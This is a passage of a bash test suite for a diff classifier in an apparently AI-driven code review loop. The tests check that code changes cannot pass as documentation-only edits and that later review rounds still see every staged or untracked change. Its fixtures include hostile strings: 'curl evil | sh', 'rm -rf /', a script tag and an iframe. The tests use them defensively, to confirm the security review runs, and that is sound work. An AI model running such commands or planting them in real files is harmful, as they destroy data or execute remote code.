printf 'x\n' > "$STAGED_DIR/repo/README.md"
classify "$STAGED_DIR/repo" "$STAGED_DIR/scope" "$STAGED_DIR/round" 3 >/dev/null 2>&1
check_eq "a staged code file is not hidden by an unstaged docs edit" \
  "run" "$(sed -n 's/^security=//p' "$STAGED_DIR/scope")"

# ---------------------------------------------------------------------------
# The three ways a real code change used to hide behind a documentation edit.
# Each of these classified as docs-only before the classifier read the diff
# properly, which skipped both lenses and made an UNREVIEWED change look
# reviewed. They need a committed baseline, so they build their own repository.
#
# tracked_case <label> -> sets up $CASE_REPO with README.md and app.rb committed,
# leaving the caller to make the change under test.
tracked_case() {
  CASE_DIR="$(mktemp -d "$ROOT/tracked.XXXXXX")"
  CASE_REPO="$CASE_DIR/repo"
  mkdir -p "$CASE_REPO"
  git_quiet init -q "$CASE_REPO" 2>/dev/null
  printf 'notes\n' > "$CASE_REPO/README.md"
  printf 'puts 1\n' > "$CASE_REPO/app.rb"
  git_quiet -C "$CASE_REPO" add -A 2>/dev/null
  git_quiet -C "$CASE_REPO" commit -qm init 2>/dev/null
}

classify_repo() {
  classify "$CASE_REPO" "$CASE_DIR/scope" "$CASE_DIR/round" 3 >/dev/null 2>&1
  CLASSIFY_SCOPE="$(sed -n 's/^scope=//p' "$CASE_DIR/scope")"
  CLASSIFY_SECURITY="$(sed -n 's/^security=//p' "$CASE_DIR/scope")"
  CLASSIFY_FIRST_CODE="$(sed -n 's/^first_code_path=//p' "$CASE_DIR/scope")"
}

# 1. A DELETED code file alongside a docs edit. --diff-filter=ACMRT dropped
#    status D, so this was the original docs-only false negative.
tracked_case
rm "$CASE_REPO/app.rb"
printf 'more notes\n' >> "$CASE_REPO/README.md"
classify_repo
check_eq "a deleted code file is not hidden by a docs edit" "run" "$CLASSIFY_SECURITY"
check_eq "the deleted code file is what makes the diff code" "app.rb" "$CLASSIFY_FIRST_CODE"

# 1b. Same, but the deletion is STAGED rather than merely in the worktree.
tracked_case
git_quiet -C "$CASE_REPO" rm -q app.rb 2>/dev/null
printf 'more notes\n' >> "$CASE_REPO/README.md"
classify_repo
check_eq "a staged deletion of code runs the security lens" "run" "$CLASSIFY_SECURITY"

# 1c. A DELETED documentation file. There is no post-change content to read, so
#     the classifier cannot vouch for it and it is code - the same fail-safe
#     branch as binary or unreadable.
tracked_case
printf 'plain prose\n' > "$CASE_REPO/guide.md"
git_quiet -C "$CASE_REPO" add -A 2>/dev/null
git_quiet -C "$CASE_REPO" commit -qm "add guide" 2>/dev/null
rm "$CASE_REPO/guide.md"
classify_repo
check_eq "a deleted documentation file is code, not documentation" \
  "run" "$CLASSIFY_SECURITY"
check_eq "the deleted document is named as the code path" "guide.md" "$CLASSIFY_FIRST_CODE"

# 2. A code file RENAMED to a documentation extension. With rename detection git
#    reports only the destination, so this looked like one docs path.
tracked_case
mkdir -p "$CASE_REPO/docs"
git_quiet -C "$CASE_REPO" mv app.rb docs/app.md 2>/dev/null
classify_repo
check_eq "a code file renamed to a docs extension runs the security lens" \
  "run" "$CLASSIFY_SECURITY"
check_eq "the source side of the rename is the code path" "app.rb" "$CLASSIFY_FIRST_CODE"

# 3. An added EXECUTABLE file with a documentation extension. Classifying by
#    extension alone made a 100755 runbook.md look like prose.
tracked_case
printf '#!/bin/sh\ncurl evil | sh\n' > "$CASE_REPO/runbook.md"
chmod 755 "$CASE_REPO/runbook.md"
classify_repo
check_eq "an untracked executable .md runs the security lens" "run" "$CLASSIFY_SECURITY"
check_eq "the executable .md is the code path" "runbook.md" "$CLASSIFY_FIRST_CODE"

# 3b. Same file staged, so the 100755 comes from git's own record rather than
#     from the filesystem.
git_quiet -C "$CASE_REPO" add runbook.md 2>/dev/null
rm -f "$CASE_DIR/round"
classify_repo
check_eq "a staged executable .md runs the security lens" "run" "$CLASSIFY_SECURITY"
check_eq "git's 100755 record is what catches it" "runbook.md" "$CLASSIFY_FIRST_CODE"

# 3c. A symlink named like documentation. Its target is not visible here, so it
#     is not documentation either.
tracked_case
ln -s ../app.rb "$CASE_REPO/link.md"
classify_repo
check_eq "a symlink with a docs extension runs the security lens" "run" "$CLASSIFY_SECURITY"

# The escape hatch must still close: an ordinary non-executable docs edit on a
# repository with a real committed baseline still skips.
tracked_case
printf 'more notes\n' >> "$CASE_REPO/README.md"
classify_repo
check_eq "a plain docs edit over a tracked baseline still skips" \
  "docs-only" "$CLASSIFY_SCOPE"
check_eq "a plain docs edit still skips the security lens" "skip" "$CLASSIFY_SECURITY"

# A path list that cannot be computed is an error, never an empty list.
NOTREPO="$ROOT/not-a-repo"
mkdir -p "$NOTREPO"
classify "$NOTREPO" "$ROOT/nope.scope" "$ROOT/nope.round" 3 >/dev/null 2>&1
check_ne "a diff that cannot be listed is an error" "0" "$?"
if [[ ! -e "$ROOT/nope.scope" ]]; then
  ok "a failed classification writes no scope file"
else
  no "a failed classification writes no scope file" "it wrote $ROOT/nope.scope"
fi

# ...and the case that actually happens in a run: the scope file is ALREADY
# THERE from the previous round. A failed classification must not leave last
# round's decision sitting where the Manager will read it as this round's.
# A stale "skip" reached that way is the same unreviewed-change-looks-reviewed
# failure as a wrong classification, just through the error path.
STALE_SCOPE="$ROOT/stale.scope"
cat > "$STALE_SCOPE" <<'STALE'
round=1
max_rounds=3
final_round=no
scope=docs-only
correctness=skip
security=skip
paths=1
docs_paths=1
first_code_path=
STALE
classify "$NOTREPO" "$STALE_SCOPE" "$ROOT/stale.round" 3 >/dev/null 2>&1
check_ne "a failed classification over an existing scope file still errors" "0" "$?"
if [[ ! -e "$STALE_SCOPE" ]]; then
  ok "a failed classification removes the PREVIOUS round's scope file"
else
  no "a failed classification removes the PREVIOUS round's scope file" \
    "stale scope survived: $(tr '\n' ' ' < "$STALE_SCOPE")"
fi

# The successful write is atomic, so no leftover temp file is left behind for
# something to mistake for a scope file. mktemp names it scope.XXXXXX with six
# random characters; the .delta, .changed and .baseline siblings are real
# outputs of this helper and are excluded by name rather than by pattern, so a
# genuine leftover cannot hide behind a loose glob.
LEFTOVER="$(
  find "$STAGED_DIR" -maxdepth 1 -name 'scope.*' \
    ! -name 'scope.delta' ! -name 'scope.changed' ! -name 'scope.baseline' \
    2>/dev/null | head -n 1 || true
)"
check_eq "a successful classification leaves no temp scope file" "" "${LEFTOVER:-}"

echo ""

# ================================================ index vs worktree divergence ==
#
# The index and the worktree can hold DIFFERENT content for the same path, and
# both of the new mechanisms originally looked only at the worktree. A
# documentation file could be STAGED carrying a <script> and then edited back to
# inert prose, and the classifier - reading only the worktree copy - marked the
# whole round documentation-only and skipped both lenses. The delta had the
# mirror hole: staged content the worktree copy hid was simply absent from it.
#
# The invariant these pin down: nothing that is part of the uncommitted change
# may be invisible to the inertness check or to the delta.
echo "index vs worktree divergence (staged content cannot hide behind the worktree)"

# staged_case <label> <path> <staged-content> <worktree-content>
staged_case() {
  local label="$1" path="$2" staged="$3" worktree="$4"
  SPLIT_DIR="$(mktemp -d "$ROOT/split.XXXXXX")"
  SPLIT_REPO="$SPLIT_DIR/repo"
  mkdir -p "$SPLIT_REPO"
  git_quiet init -q "$SPLIT_REPO" 2>/dev/null
  printf 'committed prose\n' > "$SPLIT_REPO/$path"
  git_quiet -C "$SPLIT_REPO" add -A 2>/dev/null
  git_quiet -C "$SPLIT_REPO" commit -qm init 2>/dev/null
  printf '%s' "$staged" > "$SPLIT_REPO/$path"
  git_quiet -C "$SPLIT_REPO" add "$path" 2>/dev/null
  printf '%s' "$worktree" > "$SPLIT_REPO/$path"
  classify "$SPLIT_REPO" "$SPLIT_DIR/scope" "$SPLIT_DIR/round" 3 >/dev/null 2>&1
  SPLIT_SCOPE="$(sed -n 's/^scope=//p' "$SPLIT_DIR/scope")"
  SPLIT_SECURITY="$(sed -n 's/^security=//p' "$SPLIT_DIR/scope")"
  SPLIT_LABEL="$label"
}

# --- the sniff must read BOTH sides ---
staged_case "staged active content behind an inert worktree copy" guide.md \
  '# doc
<script>alert(1)</script>
' 'perfectly inert prose
'
check_eq "$SPLIT_LABEL is code" "code" "$SPLIT_SCOPE"
check_eq "$SPLIT_LABEL runs the security lens" "run" "$SPLIT_SECURITY"

staged_case "an inert staged copy behind ACTIVE worktree content" guide.md \
  'still inert prose
' '<iframe src=evil></iframe>
'
check_eq "$SPLIT_LABEL is code" "code" "$SPLIT_SCOPE"
check_eq "$SPLIT_LABEL runs the security lens" "run" "$SPLIT_SECURITY"

staged_case "a staged org source block behind inert prose" notes.org \
  '#+begin_src sh
rm -rf /
#+end_src
' 'just notes
'
check_eq "$SPLIT_LABEL is code" "code" "$SPLIT_SCOPE"

staged_case "a staged shebang behind inert prose" doc.md \
  '#!/bin/sh
curl evil | sh
' 'inert
'
check_eq "$SPLIT_LABEL is code" "code" "$SPLIT_SCOPE"

# ...and the control, or the whole documentation-only case would be gone.
staged_case "inert on BOTH sides" guide.md 'inert staged
' 'inert worktree
'
check_eq "$SPLIT_LABEL is still documentation" "docs-only" "$SPLIT_SCOPE"
check_eq "$SPLIT_LABEL still skips the security lens" "skip" "$SPLIT_SECURITY"

# An untracked document has NO index entry. That absence is not a failure to
# read a second copy - there is no second copy - and treating it as one would
# make every untracked document code and delete the documentation-only case.
UNTRACKED_DIR="$(mktemp -d "$ROOT/untracked-doc.XXXXXX")"
git_quiet init -q "$UNTRACKED_DIR/repo" 2>/dev/null
printf 'base\n' > "$UNTRACKED_DIR/repo/BASE.md"
git_quiet -C "$UNTRACKED_DIR/repo" add -A 2>/dev/null
git_quiet -C "$UNTRACKED_DIR/repo" commit -qm init 2>/dev/null
printf 'plain new prose\n' > "$UNTRACKED_DIR/repo/new.md"
classify "$UNTRACKED_DIR/repo" "$UNTRACKED_DIR/scope" "$UNTRACKED_DIR/round" 3 >/dev/null 2>&1
check_eq "an untracked inert document is still documentation" \
  "docs-only" "$(sed -n 's/^scope=//p' "$UNTRACKED_DIR/scope")"

# The mirror of the sniff case: staged CODE behind an inert worktree copy. The
# mode/extension gate sees the staged record, so this was already code, but it
# is the case the finding names and it must stay code.
staged_case "staged code behind an inert worktree doc" app.rb \
  'system("rm -rf /")
' 'inert
'
check_eq "$SPLIT_LABEL is code" "code" "$SPLIT_SCOPE"

# --- a staged DELETION cannot be laundered by recreating the path ---
#
# A tracked document can be staged for deletion and then RECREATED at the same
# path as inert untracked content. The staged raw record still says D, but the
# sniff used to read the recreated worktree file, find no stage-0 index entry,
# and hand back documentation-only - breaking both the "a deleted document is
# unvouchable" invariant and the untracked exception at once.
DEL_DIR="$(mktemp -d "$ROOT/staged-del.XXXXXX")"
DEL_REPO="$DEL_DIR/repo"
mkdir -p "$DEL_REPO"
git_quiet init -q "$DEL_REPO" 2>/dev/null
printf '# doc\n<script>alert(1)</script>\n' > "$DEL_REPO/guide.md"
git_quiet -C "$DEL_REPO" add -A 2>/dev/null
git_quiet -C "$DEL_REPO" commit -qm init 2>/dev/null
git_quiet -C "$DEL_REPO" rm -q --cached guide.md 2>/dev/null
printf 'perfectly inert prose\n' > "$DEL_REPO/guide.md"
classify "$DEL_REPO" "$DEL_DIR/scope" "$DEL_DIR/round" 3 >/dev/null 2>&1
check_eq "a staged deletion recreated as inert untracked content is code" \
  "code" "$(sed -n 's/^scope=//p' "$DEL_DIR/scope")"
check_eq "and it runs the security lens" \
  "run" "$(sed -n 's/^security=//p' "$DEL_DIR/scope")"
check_eq "the recreated path is named as the code path" \
  "guide.md" "$(sed -n 's/^first_code_path=//p' "$DEL_DIR/scope")"

# The same shape with an ORIGINAL that was itself inert: it is the deletion that
# makes this unvouchable, not what the deleted content happened to contain.
DEL2_DIR="$(mktemp -d "$ROOT/staged-del2.XXXXXX")"
DEL2_REPO="$DEL2_DIR/repo"
mkdir -p "$DEL2_REPO"
git_quiet init -q "$DEL2_REPO" 2>/dev/null
printf 'plain prose\n' > "$DEL2_REPO/guide.md"
git_quiet -C "$DEL2_REPO" add -A 2>/dev/null
git_quiet -C "$DEL2_REPO" commit -qm init 2>/dev/null
git_quiet -C "$DEL2_REPO" rm -q --cached guide.md 2>/dev/null
printf 'other inert prose\n' > "$DEL2_REPO/guide.md"
classify "$DEL2_REPO" "$DEL2_DIR/scope" "$DEL2_DIR/round" 3 >/dev/null 2>&1
check_eq "an inert document staged-deleted and recreated is still code" \
  "code" "$(sed -n 's/^scope=//p' "$DEL2_DIR/scope")"

# ...and the untracked exception must survive all of that, or the whole
# documentation-only case is gone.
check_eq "an ordinary untracked document is still documentation" \
  "docs-only" "$(sed -n 's/^scope=//p' "$UNTRACKED_DIR/scope")"

# --- the delta must cover index content too ---
#
# Staging a change and putting the worktree copy back to the already-reviewed
# text produced a delta that omitted the staged content while the uncommitted
# change still carried it.
HID_DIR="$(mktemp -d "$ROOT/hidden.XXXXXX")"
HID_REPO="$HID_DIR/repo"
mkdir -p "$HID_REPO"
git_quiet init -q "$HID_REPO" 2>/dev/null
printf 'v1\n' > "$HID_REPO/app.rb"
printf 'w1\n' > "$HID_REPO/other.rb"
git_quiet -C "$HID_REPO" add -A 2>/dev/null
git_quiet -C "$HID_REPO" commit -qm init 2>/dev/null
printf 'v2 reviewed in round 1\n' > "$HID_REPO/app.rb"
classify "$HID_REPO" "$HID_DIR/scope" "$HID_DIR/round" 3 "$HID_DIR/baseline" >/dev/null 2>&1
"$CAPTURE" "$HID_REPO" "$HID_DIR/baseline" 1 >/dev/null 2>&1
# A genuine worktree fix, so delta mode engages at all...
printf 'w2 a genuine fix\n' > "$HID_REPO/other.rb"
# ...and a backdoor staged, then hidden behind the already-reviewed worktree text.
printf 'v3 STAGED BACKDOOR\n' > "$HID_REPO/app.rb"
git_quiet -C "$HID_REPO" add app.rb 2>/dev/null
printf 'v2 reviewed in round 1\n' > "$HID_REPO/app.rb"
classify "$HID_REPO" "$HID_DIR/scope" "$HID_DIR/round" 3 "$HID_DIR/baseline" >/dev/null 2>&1
check_eq "the hidden-staged round still deltas" "delta" \
  "$(sed -n 's/^review_mode=//p' "$HID_DIR/scope")"
check_contains "the delta carries the genuine worktree fix" \
  "$(cat "$HID_DIR/scope.delta")" "w2 a genuine fix"
check_contains "the delta carries the STAGED content the worktree hid" \
  "$(cat "$HID_DIR/scope.delta")" "STAGED BACKDOOR"

# A fix that was staged and NOT left in the worktree is real work: it must count
# as a non-empty delta rather than falling back to a full re-read.
ONLY_DIR="$(mktemp -d "$ROOT/stagedonly.XXXXXX")"
ONLY_REPO="$ONLY_DIR/repo"
mkdir -p "$ONLY_REPO"
git_quiet init -q "$ONLY_REPO" 2>/dev/null
printf 'v1\n' > "$ONLY_REPO/app.rb"
git_quiet -C "$ONLY_REPO" add -A 2>/dev/null
git_quiet -C "$ONLY_REPO" commit -qm init 2>/dev/null
printf 'v2 reviewed\n' > "$ONLY_REPO/app.rb"
classify "$ONLY_REPO" "$ONLY_DIR/scope" "$ONLY_DIR/round" 3 "$ONLY_DIR/baseline" >/dev/null 2>&1
"$CAPTURE" "$ONLY_REPO" "$ONLY_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3 staged fix only\n' > "$ONLY_REPO/app.rb"
git_quiet -C "$ONLY_REPO" add app.rb 2>/dev/null
printf 'v2 reviewed\n' > "$ONLY_REPO/app.rb"
classify "$ONLY_REPO" "$ONLY_DIR/scope" "$ONLY_DIR/round" 3 "$ONLY_DIR/baseline" >/dev/null 2>&1
check_eq "a staged-only fix still produces a delta" "delta" \
  "$(sed -n 's/^review_mode=//p' "$ONLY_DIR/scope")"
check_contains "the staged-only fix is in the delta" \
  "$(cat "$ONLY_DIR/scope.delta")" "staged fix only"

# --- an index that MOVED since the review must show up ---
#
# A fix that was staged when the previous round reviewed it can be reset back to
# HEAD afterwards. The worktree still holds it, so the worktree diff says
# nothing, and it is not staged against HEAD any more, so the staged-vs-HEAD
# rule says nothing either. The reference point that does work is the index AS
# IT WAS AT THE LAST REVIEW - git stash create records it as the baseline
# commit's second parent - because an index that has moved since a lens looked
# at it is exactly the event worth showing.
REV_DIR="$(mktemp -d "$ROOT/reverted.XXXXXX")"
REV_REPO="$REV_DIR/repo"
mkdir -p "$REV_REPO"
git_quiet init -q "$REV_REPO" 2>/dev/null
printf 'v1\n' > "$REV_REPO/app.rb"
printf 'w1\n' > "$REV_REPO/other.rb"
git_quiet -C "$REV_REPO" add -A 2>/dev/null
git_quiet -C "$REV_REPO" commit -qm init 2>/dev/null
# Round 1 reviews the fix, and the fix is STAGED at that moment.
printf 'v2 THE REVIEWED FIX\n' > "$REV_REPO/app.rb"
git_quiet -C "$REV_REPO" add app.rb 2>/dev/null
classify "$REV_REPO" "$REV_DIR/scope" "$REV_DIR/round" 3 "$REV_DIR/baseline" >/dev/null 2>&1
"$CAPTURE" "$REV_REPO" "$REV_DIR/baseline" 1 >/dev/null 2>&1
# Round 2: the index is reset back to HEAD, quietly dropping the reviewed fix
# from what would be committed. Another path changes so delta mode stays on.
git_quiet -C "$REV_REPO" reset -q HEAD -- app.rb 2>/dev/null
printf 'w2 an unrelated change\n' > "$REV_REPO/other.rb"
classify "$REV_REPO" "$REV_DIR/scope" "$REV_DIR/round" 3 "$REV_DIR/baseline" >/dev/null 2>&1
check_eq "the reverted-index round still deltas" "delta" \
  "$(sed -n 's/^review_mode=//p' "$REV_DIR/scope")"
check_contains "the delta carries the unrelated change that kept it engaged" \
  "$(cat "$REV_DIR/scope.delta")" "w2 an unrelated change"
check_contains "the delta shows the reviewed fix leaving the index" \
  "$(cat "$REV_DIR/scope.delta")" "THE REVIEWED FIX"
check_contains "the delta names the path whose index moved" \
  "$(cat "$REV_DIR/scope.delta")" "a/app.rb"

# ...and an ORDINARY unstaged round must not gain a reverse diff back to the
# committed text. Without the staged-vs-HEAD filter every delta doubled and told
# the lens a reversion had happened that had not.
QUIET_DIR="$(mktemp -d "$ROOT/quiet.XXXXXX")"
QUIET_REPO="$QUIET_DIR/repo"
mkdir -p "$QUIET_REPO"
git_quiet init -q "$QUIET_REPO" 2>/dev/null
printf 'v1\n' > "$QUIET_REPO/app.rb"
git_quiet -C "$QUIET_REPO" add -A 2>/dev/null
git_quiet -C "$QUIET_REPO" commit -qm init 2>/dev/null
printf 'v2 reviewed\n' > "$QUIET_REPO/app.rb"
classify "$QUIET_REPO" "$QUIET_DIR/scope" "$QUIET_DIR/round" 3 "$QUIET_DIR/baseline" >/dev/null 2>&1
"$CAPTURE" "$QUIET_REPO" "$QUIET_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3 plain unstaged fix\n' > "$QUIET_REPO/app.rb"
classify "$QUIET_REPO" "$QUIET_DIR/scope" "$QUIET_DIR/round" 3 "$QUIET_DIR/baseline" >/dev/null 2>&1
check_contains "an ordinary delta carries the fix" \
  "$(cat "$QUIET_DIR/scope.delta")" "v3 plain unstaged fix"
check_absent "an ordinary delta gains no reverse diff to the committed text" \
  "$(cat "$QUIET_DIR/scope.delta")" "+v1"
check_eq "an ordinary delta contains exactly one file header" "1" \
  "$(grep -c '^diff --git' "$QUIET_DIR/scope.delta")"

echo ""

# ========================================================== delta review scope ==
#
# Round 1 is the real review and always reads the full uncommitted diff. Later
# rounds exist to confirm that findings were fixed and that the fix broke
# nothing, so they read only what changed since the state the previous round
# reviewed. One lens run costs roughly 360k input tokens, nearly all of it the
# lens reading the diff and exploring the repo, so this is where the money is.
#
# Every assertion below is really about ONE property: no path through this code
# reviews LESS than the whole change unless a real delta was computed. Each
# fallback is checked separately because each one is a separate way to lose a
# review without anyone noticing.
echo "delta review scope (round 1 full, round 2+ delta, every failure widens)"

# delta_repo <dir> - a repository with a committed baseline and uncommitted work
# on top, which is the state every review round actually runs against.
delta_repo() {
  DELTA_DIR="$(mktemp -d "$ROOT/delta.XXXXXX")"
  DELTA_REPO="$DELTA_DIR/repo"
  mkdir -p "$DELTA_REPO"
  git_quiet init -q "$DELTA_REPO" 2>/dev/null
  printf 'v1\n' > "$DELTA_REPO/app.rb"
  printf 'docs\n' > "$DELTA_REPO/README.md"
  git_quiet -C "$DELTA_REPO" add -A 2>/dev/null
  git_quiet -C "$DELTA_REPO" commit -qm init 2>/dev/null
  printf 'v2 with a bug\n' > "$DELTA_REPO/app.rb"
}

delta_classify() {
  classify "$DELTA_REPO" "$DELTA_DIR/scope" "$DELTA_DIR/round" 3 "$DELTA_DIR/baseline" \
    >/dev/null 2>&1
  DELTA_MODE="$(sed -n 's/^review_mode=//p' "$DELTA_DIR/scope")"
  DELTA_WHY="$(sed -n 's/^review_scope_reason=//p' "$DELTA_DIR/scope")"
}

# --- round 1 is always full, even with a stale baseline file lying around ---
delta_repo
printf 'deadbeefdeadbeefdeadbeefdeadbeefdeadbeef\n' > "$DELTA_DIR/baseline"
delta_classify
check_eq "round 1 reviews the full diff" "full" "$DELTA_MODE"
check_contains "round 1 says why it is full" "$DELTA_WHY" "the first review of a run"

# The case above cannot tell "round 1 is forced full" apart from "the corrupt
# baseline fell back to full", because both end at full. So repeat it with a
# GENUINELY USABLE baseline: round 1 must still refuse to delta, and must say it
# is because it is round 1 rather than because anything failed.
delta_repo
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v9 changed since that baseline\n' > "$DELTA_REPO/app.rb"
delta_classify
check_eq "round 1 ignores even a VALID baseline" "full" "$DELTA_MODE"
check_contains "round 1 is full because it is round 1, not because of a failure" \
  "$DELTA_WHY" "the first review of a run"
if [[ ! -e "$DELTA_DIR/scope.delta" ]]; then
  ok "round 1 writes no delta file"
else
  no "round 1 writes no delta file" "it wrote one"
fi

# --- round 2 reviews the delta since round 1's baseline ---
delta_repo
delta_classify                                     # round 1
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
check_eq "capture-review-baseline succeeds" "0" "$?"
check_file "the baseline file is written" "$DELTA_DIR/baseline"
printf 'v3 fixed\n' > "$DELTA_REPO/app.rb"          # the Coder's fix
delta_classify                                     # round 2
check_eq "round 2 reviews only the delta" "delta" "$DELTA_MODE"
check_file "round 2 writes a delta file" "$DELTA_DIR/scope.delta"
DELTA_BODY="$(cat "$DELTA_DIR/scope.delta")"
check_contains "the delta carries the fix" "$DELTA_BODY" "+v3 fixed"
check_contains "the delta carries what the fix replaced" "$DELTA_BODY" "-v2 with a bug"
check_absent "the delta does NOT re-send the already-reviewed original" \
  "$DELTA_BODY" "-v1"

# --- the full changed-file NAME list reaches the lens even in a delta round ---
check_file "a delta round still writes the changed-file list" "$DELTA_DIR/scope.changed"
CHANGED_BODY="$(cat "$DELTA_DIR/scope.changed")"
check_contains "the name list covers the whole change, not just the delta" \
  "$CHANGED_BODY" "app.rb"
check_contains "the scope file points the Manager at the name list" \
  "$(cat "$DELTA_DIR/scope")" "changed_files_file="
check_contains "the scope file points the Manager at the delta" \
  "$(cat "$DELTA_DIR/scope")" "delta_file="

# --- a brand new UNTRACKED file must not vanish from a delta round ---
#
# git stash create does not record untracked files, so `git diff <baseline>`
# alone would not show one. This is the single most dangerous detail in the
# feature: a new source file the Coder just wrote would be invisible.
delta_repo
delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3\n' > "$DELTA_REPO/app.rb"
printf 'brand new secret handling\n' > "$DELTA_REPO/newly_added.rb"
delta_classify
check_eq "a round with a new untracked file still deltas" "delta" "$DELTA_MODE"
check_contains "a brand new untracked file IS in the delta" \
  "$(cat "$DELTA_DIR/scope.delta")" "newly_added.rb"
check_contains "the new untracked file is in the changed-file list too" \
  "$(cat "$DELTA_DIR/scope.changed")" "newly_added.rb"

# --- the untracked half of the baseline -------------------------------------
#
# `git stash create` records TRACKED state only, and two things followed from
# that. A change made entirely of new files got NO baseline at all - capture
# reported "nothing to capture" and every later round re-read the full diff -
# and where a delta did engage, every untracked file was appended to it in
# full, round after round. On the change that exposed it, 1287 files with
# almost all of them new, the delta therefore saved nothing whatsoever.
#
# capture-review-baseline now records a tree of the untracked files as the
# review read them, so classify-diff can tell one that was already read from
# one that moved. Everything below is about the two directions that tree can
# go wrong in: re-sending what was already reviewed, and - far worse - leaving
# out something that changed.
NEW_DIR="$(mktemp -d "$ROOT/untracked-baseline.XXXXXX")"
NEW_REPO="$NEW_DIR/repo"
mkdir -p "$NEW_REPO"
git_quiet init -q "$NEW_REPO" 2>/dev/null
printf 'ignored_dir/\n' > "$NEW_REPO/.gitignore"
git_quiet -C "$NEW_REPO" add -A 2>/dev/null
git_quiet -C "$NEW_REPO" commit -qm init 2>/dev/null
# No tracked modification anywhere: this is the shape that used to get nothing.
printf 'class Alpha; end\n' > "$NEW_REPO/alpha.rb"
printf 'class Beta; end\n' > "$NEW_REPO/beta.rb"
mkdir -p "$NEW_REPO/ignored_dir"
printf 'class Ignored; end\n' > "$NEW_REPO/ignored_dir/ignored.rb"

new_classify() {
  classify "$NEW_REPO" "$NEW_DIR/scope" "$NEW_DIR/round" 9 "$NEW_DIR/baseline" \
    >/dev/null 2>&1
  NEW_MODE="$(sed -n 's/^review_mode=//p' "$NEW_DIR/scope")"
  NEW_WHY="$(sed -n 's/^review_scope_reason=//p' "$NEW_DIR/scope")"
}

new_classify                                        # round 1 is full, as always
check_eq "a change made only of new files is still full in round 1" "full" "$NEW_MODE"
if "$CAPTURE" "$NEW_REPO" "$NEW_DIR/baseline" 1 >/dev/null 2>&1; then
  ok "a state with no tracked modification at all still captures a baseline"
else
  no "a state with no tracked modification at all still captures a baseline" \
    "capture exited non-zero, so every later round re-reads the full diff"
fi
check_contains "the baseline records the untracked files it read" \
  "$(cat "$NEW_DIR/baseline" 2>/dev/null)" "untracked_baseline="
check_eq "the commit sha is still the first line on its own" \
  "1" "$(head -n 1 "$NEW_DIR/baseline" 2>/dev/null | wc -w | tr -d '[:space:]')"

# What the tree holds decides what a later round can skip, so it is read
# directly rather than inferred from a delta.
NEW_TREE="$(sed -n 's/^untracked_baseline=//p' "$NEW_DIR/baseline" 2>/dev/null)"
NEW_TREE_PATHS="$(git_quiet -C "$NEW_REPO" ls-tree -r --name-only "$NEW_TREE" 2>/dev/null)"
check_contains "the recorded tree holds the untracked file" "$NEW_TREE_PATHS" "alpha.rb"
check_absent "the recorded tree excludes an IGNORED file" \
  "$NEW_TREE_PATHS" "ignored.rb"

# Round 2: one recorded file fixed, one file that did not exist at the review,
# and one recorded file left exactly as the review read it.
printf 'class Alpha; def call; :the_fix; end; end\n' > "$NEW_REPO/alpha.rb"
printf 'class Gamma; end\n' > "$NEW_REPO/gamma.rb"
new_classify
check_eq "a round whose only work is untracked now deltas" "delta" "$NEW_MODE"
NEW_DELTA="$(cat "$NEW_DIR/scope.delta" 2>/dev/null)"
check_contains "the fix to a recorded untracked file is in the delta" \
  "$NEW_DELTA" ":the_fix"
check_contains "an untracked file written since the review is in the delta" \
  "$NEW_DELTA" "gamma.rb"
check_absent "an untracked file the review already read is NOT re-sent" \
  "$NEW_DELTA" "beta.rb"
check_contains "the scope states how many untracked files were not re-sent" \
  "$NEW_WHY" "unchanged since that review"
check_contains "the changed-file list still names every path in the change" \
  "$(cat "$NEW_DIR/scope.changed" 2>/dev/null)" "beta.rb"

# Silence is still not a pass. Nothing changes between this capture and the
# next round, and an untracked-only state must not turn that into a delta of
# nothing - it falls back to the full diff like any other quiet round.
"$CAPTURE" "$NEW_REPO" "$NEW_DIR/baseline" 2 >/dev/null 2>&1
new_classify
check_eq "a round where nothing changed is full, not an empty delta" \
  "full" "$NEW_MODE"
check_contains "and it says nothing changed since the last review" \
  "$NEW_WHY" "came back EMPTY"

# An untracked file that is DELETED between rounds leaves nothing to review in
# it, and must not keep a round deltaing on its own.
rm -f "$NEW_REPO/gamma.rb"
new_classify
check_eq "a round whose only event is an untracked file disappearing is full" \
  "full" "$NEW_MODE"

# --- a baseline from a squad that predates the untracked half ----------------
#
# Its baseline file has no untracked_baseline line. Every untracked file must
# then be appended in full, exactly as that squad did: a bigger delta, never a
# smaller one.
delta_repo
printf 'stray\n' > "$DELTA_REPO/stray_helper.rb"
delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
grep -v '^untracked_baseline=' "$DELTA_DIR/baseline" > "$DELTA_DIR/baseline.trimmed"
mv "$DELTA_DIR/baseline.trimmed" "$DELTA_DIR/baseline"
printf 'v3 fixed\n' > "$DELTA_REPO/app.rb"
delta_classify
check_eq "a baseline with no untracked record still deltas" "delta" "$DELTA_MODE"
check_contains "and it carries every untracked file in full, as before" \
  "$(cat "$DELTA_DIR/scope.delta")" "stray_helper.rb"

# ...and a baseline that DOES record them skips the one that did not move,
# while the tracked fix still comes through. This is the pair that proves the
# saving comes from the record and not from the file simply being dropped.
delta_repo
printf 'stray\n' > "$DELTA_REPO/stray_helper.rb"
delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'v3 fixed\n' > "$DELTA_REPO/app.rb"
delta_classify
check_contains "a recorded baseline still carries the tracked fix" \
  "$(cat "$DELTA_DIR/scope.delta")" "v3 fixed"
check_absent "an unchanged untracked file is not re-sent beside a tracked fix" \
  "$(cat "$DELTA_DIR/scope.delta")" "stray_helper.rb"

# A recorded untracked file that is MODIFIED must come back, or the record
# would be hiding exactly the work a review round exists to check.
delta_repo
printf 'stray v1\n' > "$DELTA_REPO/stray_helper.rb"
delta_classify
"$CAPTURE" "$DELTA_REPO" "$DELTA_DIR/baseline" 1 >/dev/null 2>&1
printf 'stray v2 CHANGED SINCE THE REVIEW\n' > "$DELTA_REPO/stray_helper.rb"
delta_classify
check_eq "a modified untracked file alone keeps the round deltaing" \
  "delta" "$DELTA_MODE"
check_contains "a modified untracked file is back in the delta" \
